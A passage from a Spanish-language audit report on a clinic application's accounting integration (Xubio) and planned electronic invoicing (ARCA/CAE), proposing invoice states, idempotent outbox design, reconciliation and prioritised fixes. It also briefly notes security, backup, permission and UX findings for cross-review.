| **Liquidación cerrada como documento inmutable** | Base de la factura | `cierre` guarda solo totales por nombre (INT2-20) |
| Desglose por concepto con neto, alícuota e IVA | Renglones e importes del comprobante | Se recalcula en el navegador |
| Comprobante con estado, número, CAE y vencimiento | Saber qué se emitió | No existe |
| Vínculo cobro ↔ comprobante (un cobro puede cubrir parte de una factura y al revés) | Conciliación | Solo la marca A/B |
| Notas de crédito y débito asociadas a un comprobante | Corregir sin borrar | Los ajustes de cierre son internos |
| Moneda y cotización del comprobante | Cobros en dólares | Existe en cobros (`usd`, `tc`), no en comprobantes |
| Bandeja de salida con clave de "no repetir" | Reintentos sin duplicar | No existe (INT2-01, INT2-08) |

**¿Alcanza el `cierre` como base?** No. Sirve la idea (congelar y llevar los cambios como ajuste). Para ser base de una factura le falta: un id fijo por período (`cierre-sem-2026-11-30`), un renglón por médico con **id de médico**, CUIT y condición copiados en ese momento, el detalle por cirugía (módulo, tiempo, insumos con neto, alícuota e IVA), un número correlativo de liquidación por médico, que el cálculo lo haga o lo verifique el servidor, y que "reabrir" no sea posible si ya hay un comprobante emitido (ahí corresponde nota de crédito o débito).

### Flujo y estados
1. **Cierre** del período → el servidor crea una **liquidación** por médico (documento fijo, con número).
2. Administración revisa y aprieta "Facturar" → se crea el **comprobante** en estado `borrador` con sus renglones.
3. "Emitir" → pasa a `pendiente` y entra en la **bandeja de salida** (en la misma transacción).
4. Un proceso del servidor toma la salida → `enviando` → resultado: `autorizado` (guarda número, CAE y vencimiento) / `rechazado` (guarda el motivo; se corrige y se reemite con otra clave) / `incierto` (sin respuesta).
5. `incierto` **nunca** se reintenta a ciegas: primero se consulta (en Xubio por `externalId`; en ARCA por último número autorizado y consulta del comprobante). Solo si no existe, se reenvía.
6. El PDF con CAE y QR se guarda y se envía por mail desde la misma bandeja.
7. Correcciones posteriores: nota de crédito o débito con el comprobante original asociado. Nunca se edita ni se borra un `autorizado`.
8. Los **cobros** se imputan a comprobantes (tabla de imputaciones). El saldo del médico = comprobantes − cobros imputados.

### Idempotencia
- Clave del comprobante: `fac:<id de liquidación>:<tipo>` única en la base. La bandeja tiene `clave` única; "crear si no existe".
- Numeración: si es por Xubio, la da Xubio. Si es directa, último autorizado + 1 dentro de un candado por punto de venta y tipo, y el número se confirma solo al recibir el CAE.
- Mismo mecanismo para compras a Xubio (corrige INT2-01) y mails (corrige INT2-08).

### Conciliación
- **Diaria (pantalla "Pendientes de integración"):** salidas `incierto` o `fallido`; comprobantes `autorizado` sin PDF enviado; facturas de compra enviadas y luego modificadas o anuladas (INT2-04).
- **Mensual:** comprobantes emitidos por punto de venta y tipo contra "Mis Comprobantes" de ARCA (se descarga y se importa) y contra Xubio; liquidaciones cerradas sin comprobante; cobros sin imputar; compras cargadas con CAE del QR contra "Comprobantes recibidos".

### Qué conviene cambiar AHORA para no rehacer después (en orden)
1. **Cerrar los agujeros de Xubio de hoy** (INT2-01, INT2-02, INT2-04) con una primera versión de la bandeja de salida. 14-20 h. Es el mismo mecanismo que usará la facturación.
2. **Treelan por conexión cifrada** y cambio de clave (INT2-06). 2 h más la gestión de red.
3. **Padrón de médicos con id, CUIT y condición frente al IVA**; `medId` y `provId` en los registros nuevos (INT2-18). 16-24 h.
4. **Validación en modo rechazar, unicidad y versión de esquema** (INT2-17). 12-16 h.
5. **Liquidación cerrada como documento fijo** hecho por el servidor, con id por período y detalle (INT2-20, INT2-10). 16-24 h.
6. Mail desde la bandeja de salida y guardado del PDF (INT2-08 a INT2-10). 8-10 h.
7. Importación con id por fila y exportación CSV segura (INT2-13 a INT2-16). 8-12 h.
8. Recién entonces: comprobantes, emisión en homologación, notas de crédito, imputación de cobros, conciliación. 40-60 h por Xubio; 80-120 h directo.

Nota de arquitectura: la emisión fiscal no puede vivir en el navegador. Numeración, CAE y estados tienen que estar en el servidor, en tablas propias, aunque el resto de la app siga igual.

## Nota propuesta para la dimensión

**Integraciones y facturación: 2,2 sobre 5** (la vez anterior: 38/100, equivalente a 1,9).

Suma: se corrigieron bien cuatro defectos de base (sincronización, cola, reemplazo de registros, copia local); el historial ahora firma con usuario, IP y valor anterior; el mail tiene permiso y registro; existe una primera integración contable que en el caso normal manda bien los datos (tipos, netos, IVA, percepciones), rechaza lo incompleto con mensajes claros y maneja el token; Treelan registra sus lecturas y no rompe lo anterior cuando falla; todas las integraciones se pueden redirigir a simulados; no hay secretos en los registros.

Resta: la integración nueva con el sistema contable duplica comprobantes ante fallas comunes y no tiene control de permisos (INT2-01, INT2-02); la clave de Treelan viaja sin cifrar (INT2-06); siguen dos errores comprobados de la importación de caja (INT2-13, INT2-14); el servidor todavía acepta datos sin sentido y duplicados de negocio (INT2-17); médicos sin identificador (INT2-18); y la facturación electrónica sigue sin base de datos que la sostenga (INT2-20). No hay ninguna prueba automática de integraciones.

## Recomendaciones (resumen)

1. Esta semana: permiso y autor real en "Enviar a Xubio"; bloquear el envío de facturas en dólares hasta definir el criterio; Treelan por `https` y clave nueva.
2. Antes de que los contadores usen Xubio como fuente: bandeja de salida con estado "incierto" y consulta previa al reintento; probar en la cuenta de prueba de Xubio qué hace con un `externalId` repetido, la nota de crédito y los códigos 6 y 99.
3. Antes de la facturación: padrón de médicos con CUIT y condición frente al IVA, liquidación cerrada inmutable, validación en modo rechazar.
4. Llevar los simulados y scripts de esta auditoría a `pruebas/` y al CI.
5. Definir por escrito qué datos pueden salir a terceros (IA, Xubio, correo, servidor en el exterior) y por cuánto tiempo se guarda la agenda de Treelan.

## Hallazgos de otras especialidades vistos al pasar (para revisión cruzada)

- **Seguridad:** 12 intentos simultáneos de código de médico equivocado desde una misma IP devolvieron los 12 "401" (el freno de 10 intentos se evalúa antes de anotar; en paralelo no frena) (`portal2.txt`). El límite de IA, mail y Xubio es por IP, compartida por toda la clínica.
- **Datos / backup:** `/api/backup` no incluye `treelan_dia`, `doc_history`, `usuarios`, `medicos` ni los archivos (`blobs`). La cola de pendientes del celular sigue en `localStorage`.
- **Financiero:** se pueden guardar dos cierres vivos del mismo período; `ajustesCalc` recorre todos los cierres (posible ajuste duplicado; no lo probé en pantalla). El cierre guarda totales por nombre de médico. La marca "No facturado (B)" en cobros y el "IVA sobre un porcentaje del neto" de plástica tienen implicancia fiscal.
- **Permisos:** la Jefa de quirófano puede enviar liquidaciones por mail y escribir registros `xubio`; conviene confirmar que es lo deseado.
- **UX:** al fallar Xubio por tiempo, el mensaje "Probá de nuevo en un rato" induce al duplicado. El parser de montos lee `1,234.56` (formato de Estados Unidos) como 1,23456.
- **Testing:** `EXTRA_ENV` de `/tmp/audit2/srv.sh` solo funciona si empieza con `env` (por ejemplo `EXTRA_ENV="env VALIDACION=rechazar"`); tal como está documentado en el brief, falla y el servidor no arranca.
